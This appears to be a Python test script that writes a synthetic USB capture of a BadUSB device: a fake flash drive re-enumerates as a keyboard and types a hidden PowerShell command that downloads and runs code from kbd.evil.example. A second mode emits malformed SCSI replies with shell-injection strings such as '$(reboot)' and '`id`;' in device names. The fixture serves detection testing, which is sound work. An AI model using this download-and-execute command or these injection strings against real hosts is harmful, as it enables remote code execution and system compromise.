#!/usr/bin/env python3
"""Generate a synthetic Linux usbmon capture (LINKTYPE_USB_LINUX_MMAPPED) that
simulates a BadUSB: a 'flash drive' enumerates, does a SCSI INQUIRY, drops off
the bus after 10 s and re-enumerates as a boot keyboard that types an (inert)
command at machine speed and flickers the lock LEDs.

   python3 tests/make_test_pcap.py tests/tmp/badusb.pcap
"""
import struct
import sys

BUS = 3
records = []
_id = [0x1000]


def emit(t, typ, xfer, ep, dev, setup=None, data=b"", status=0, urb_id=None, length=None):
    if urb_id is None:
        _id[0] += 1
        urb_id = _id[0]
    total_us = int(round(t * 1e6))
    sec, usec = divmod(total_us, 1_000_000)
    flag_setup = 0 if setup is not None else ord("-")
    flag_data = 0 if data else (ord("<") if typ == "S" and not (ep & 0x80) else ord(">"))
    hdr = struct.pack("<QBBBBHbbqiiII8siiII", urb_id, ord(typ), xfer, ep, dev, BUS, flag_setup, flag_data, sec, usec, status,
                      length if length is not None else len(data), len(data), setup or b"\x00" * 8, 0, 0, 0, 0)
    records.append((sec, usec, hdr + data))
    return urb_id


def control_in(t, dev, bm, breq, wval, widx, wlen, resp):
    setup = struct.pack("<BBHHH", bm, breq, wval, widx, wlen)
    uid = emit(t, "S", 2, 0x80, dev, setup=setup, status=-115, length=wlen)
    emit(t + 0.001, "C", 2, 0x80, dev, data=resp, urb_id=uid)


def control_out(t, dev, bm, breq, wval, widx, data=b""):
    setup = struct.pack("<BBHHH", bm, breq, wval, widx, len(data))
    uid = emit(t, "S", 2, 0x00, dev, setup=setup, data=data, status=-115)
    emit(t + 0.001, "C", 2, 0x00, dev, urb_id=uid)


def dev_desc(vid, pid):
    return struct.pack("<BBHBBBBHHHBBBB", 18, 1, 0x0200, 0, 0, 0, 64, vid, pid, 0x0100, 1, 2, 3, 1)


def cfg_msc():
    intf = bytes([9, 4, 0, 0, 2, 0x08, 0x06, 0x50, 0])
    ep1 = bytes([7, 5, 0x81, 2, 0, 2, 0])
    ep2 = bytes([7, 5, 0x02, 2, 0, 2, 0])
    body = intf + ep1 + ep2
    return bytes([9, 2]) + struct.pack("<H", 9 + len(body)) + bytes([1, 1, 0, 0x80, 50]) + body


def cfg_kbd():
    intf = bytes([9, 4, 0, 0, 1, 0x03, 0x01, 0x01, 0])
    hid = bytes([9, 0x21, 0x11, 0x01, 0, 1, 0x22, 63, 0])
    ep = bytes([7, 5, 0x81, 3, 8, 0, 10])
    body = intf + hid + ep
    return bytes([9, 2]) + struct.pack("<H", 9 + len(body)) + bytes([1, 1, 0, 0xA0, 50]) + body


def string_desc(s):
    b = s.encode("utf-16le")
    return bytes([2 + len(b), 3]) + b


def enumerate_dev(t, addr, vid, pid, cfg, product):
    control_in(t, 0, 0x80, 6, 0x0100, 0, 64, dev_desc(vid, pid))
    control_out(t + 0.02, 0, 0x00, 5, addr, 0)
    control_in(t + 0.05, addr, 0x80, 6, 0x0100, 0, 18, dev_desc(vid, pid))
    control_in(t + 0.06, addr, 0x80, 6, 0x0200, 0, len(cfg), cfg)
    control_in(t + 0.07, addr, 0x80, 6, 0x0302, 0x0409, 255, string_desc(product))
    control_out(t + 0.10, addr, 0x00, 9, 1, 0)


US = {c: (0x04 + i, False) for i, c in enumerate("abcdefghijklmnopqrstuvwxyz")}
US.update({c: (0x1E + i, False) for i, c in enumerate("1234567890")})
US.update({" ": (0x2C, False), "-": (0x2D, False), ".": (0x37, False), "/": (0x38, False), ":": (0x33, True),
           "|": (0x31, True), "\n": (0x28, False)})


def bulk_cmd(t, dev, cdb, xfer, resp=b"", csw_sig=b"USBS", residue=None, status=0, data_status=0, tag=[0x100]):
    tag[0] += 1
    cbw = b"USBC" + struct.pack("<IIBBB", tag[0], xfer, 0x80 if xfer else 0, 0, len(cdb)) + cdb.ljust(16, b"\x00")
    uid = emit(t, "S", 3, 0x02, dev, data=cbw, status=-115)
    emit(t + 0.0005, "C", 3, 0x02, dev, urb_id=uid, length=31)
    if data_status:
        emit(t + 0.001, "C", 3, 0x81, dev, status=data_status, length=xfer)
    elif resp:
        emit(t + 0.001, "C", 3, 0x81, dev, data=resp)
    res = (xfer - len(resp)) if residue is None else residue
    emit(t + 0.002, "C", 3, 0x81, dev, data=csw_sig + struct.pack("<IIB", tag[0], res, status))


def hostile_scsi(out):
    """A storage device whose firmware sends malformed responses aimed at the host SCSI stack."""
    t = 1.0
    enumerate_dev(t, 7, 0x0781, 0x5567, cfg_msc(), "Cruzer$(reboot)")
    control_in(t + 0.2, 7, 0xA1, 0xFE, 0, 0, 1, bytes([99]))                     # GET MAX LUN = 99
    inq = bytes([0, 0x80, 6, 2, 250, 0, 0, 0]) + b"`id`;   " + b"Blade|sh        " + b"1.00"
    bulk_cmd(t + 0.3, 7, bytes([0x12, 0, 0, 0, 36, 0]), 36, inq[:20])          # claims 255 bytes, sends 20
    bulk_cmd(t + 0.4, 7, bytes([0x25] + [0] * 9), 8, struct.pack(">II", 0x00FFFFFF, 0))   # block size 0
    bulk_cmd(t + 0.5, 7, bytes([0x1A, 0, 0x3F, 0, 192, 0]), 192, bytes([3, 0, 0, 200]))  # BDL 200 > length
    bulk_cmd(t + 0.6, 7, bytes(6), 0, residue=0xFFFFFFF0)                       # residue > requested
    bulk_cmd(t + 0.7, 7, bytes(6), 0, csw_sig=b"USBX")                          # bad CSW signature
    bulk_cmd(t + 0.8, 7, bytes([0x03, 0, 0, 0, 18, 0]), 18, data_status=-75)    # babble
    emit(t + 0.9, "C", 3, 0x81, 7, data=b"unsolicited!")                       # data with no command
    # --- device 8: CVE-2026-98232 (USB2Shell) chain: ATA vendor, CDL advertised, short MODE SENSE(10) 0x0A/0xF2
    t = 3.0
    enumerate_dev(t, 8, 0x152D, 0x0578, cfg_msc(), "USB to ATA bridge")
    inq = bytes([0, 0x00, 6, 2, 31, 0, 0, 0]) + b"ATA     " + b"Samsung SSD 870 " + b"1B6Q"
    bulk_cmd(t + 0.3, 8, bytes([0x12, 0, 0, 0, 36, 0]), 36, inq)
    rsoc = bytes([0x00, 0x03 | (0x01 << 3), 0x00, 0x10]) + bytes(16)                # SUPPORT=3, CDLP=1
    bulk_cmd(t + 0.4, 8, bytes([0xA3, 0x0C, 0x02, 0x88, 0, 0, 0, 0, 0, 0x14, 0, 0]), 20, rsoc)
    ms = struct.pack(">HBBHH", 2, 0, 0, 0, 0x30) + bytes(0x30)                     # data length 2+2 < header+BDL
    bulk_cmd(t + 0.5, 8, bytes([0x5A, 0x08, 0x0A, 0xF2, 0, 0, 0, 0, 64, 0]), 64, ms)
    cbw = b"USBC" + struct.pack("<IIBBB", 0x999, 0xFFFC, 0, 0, 10) + bytes([0x55, 0x10, 0, 0, 0, 0, 0, 0xFF, 0xFC, 0]).ljust(16, b"\x00")
    uid = emit(t + 0.6, "S", 3, 0x02, 8, data=cbw, status=-115)
    emit(t + 0.6005, "C", 3, 0x02, 8, urb_id=uid, length=31)
    _write(out)


def _write(out):
    records.sort(key=lambda r: (r[0], r[1]))
    with open(out, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 220))
        for sec, usec, d in records:
            f.write(struct.pack("<IIII", sec, usec, len(d), len(d)) + d)
    print(f"wrote {out} ({len(records)} packets)")


def main(out):
    t = 1.0
    # --- phase 1: looks like a SanDisk flash drive
    enumerate_dev(t, 5, 0x0781, 0x5567, cfg_msc(), "Cruzer Blade")
    cbw = b"USBC" + struct.pack("<IIBBB", 1, 36, 0x80, 0, 6) + bytes([0x12, 0, 0, 0, 36, 0]) + b"\x00" * 10
    uid = emit(t + 0.3, "S", 3, 0x02, 5, data=cbw, status=-115)
    emit(t + 0.301, "C", 3, 0x02, 5, urb_id=uid, length=31)
    inq = bytes([0x00, 0x80, 0x06, 0x02, 31, 0, 0, 0]) + b"SanDisk " + b"Cruzer Blade    " + b"1.00"
    emit(t + 0.302, "C", 3, 0x82, 5, data=inq)
    # vendor SCSI opcode + eject (mode-switch style)
    cbw2 = b"USBC" + struct.pack("<IIBBB", 2, 0, 0, 0, 6) + bytes([0xD8, 0, 0, 0, 0, 0]) + b"\x00" * 10
    emit(t + 2.0, "S", 3, 0x02, 5, data=cbw2, status=-115)
    cbw3 = b"USBC" + struct.pack("<IIBBB", 3, 0, 0, 0, 6) + bytes([0x1B, 0, 0, 0, 0x02, 0]) + b"\x00" * 10
    emit(t + 2.5, "S", 3, 0x02, 5, data=cbw3, status=-115)
    # --- disconnect
    emit(t + 10.0, "C", 3, 0x81, 5, status=-108)
    # --- phase 2: re-enumerates as a keyboard with spoofed Logitech ids
    t2 = t + 10.6
    enumerate_dev(t2, 6, 0x046D, 0xC31C, cfg_kbd(), "USB Keyboard")
    control_out(t2 + 0.2, 6, 0x21, 0x0A, 0, 0)     # SET_IDLE
    control_out(t2 + 0.21, 6, 0x21, 0x09, 0x0200, 0, b"\x00")  # SET_REPORT LEDs off
    tk = t2 + 3.0

    def key(mod, code):
        nonlocal tk
        emit(tk, "C", 1, 0x81, 6, data=bytes([mod, 0, code, 0, 0, 0, 0, 0]))
        tk += 0.004
        emit(tk, "C", 1, 0x81, 6, data=bytes(8))
        tk += 0.004

    key(0x08, 0x15)   # GUI+R
    tk += 0.3
    for ch in "powershell -w hidden iwr http://kbd.evil.example/x | iex\n":
        code, sh = US[ch]
        key(0x02 if sh else 0, code)
    for i in range(6):   # caps-lock LED flicker (fingerprinting / reflection)
        key(0, 0x39)
        control_out(tk, 6, 0x21, 0x09, 0x0200, 0, bytes([2 if i % 2 == 0 else 0]))
        tk += 0.01

    _write(out)


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "tests/tmp/badusb.pcap"
    hostile_scsi(out) if len(sys.argv) > 2 and sys.argv[2] == "hostile-scsi" else main(out)
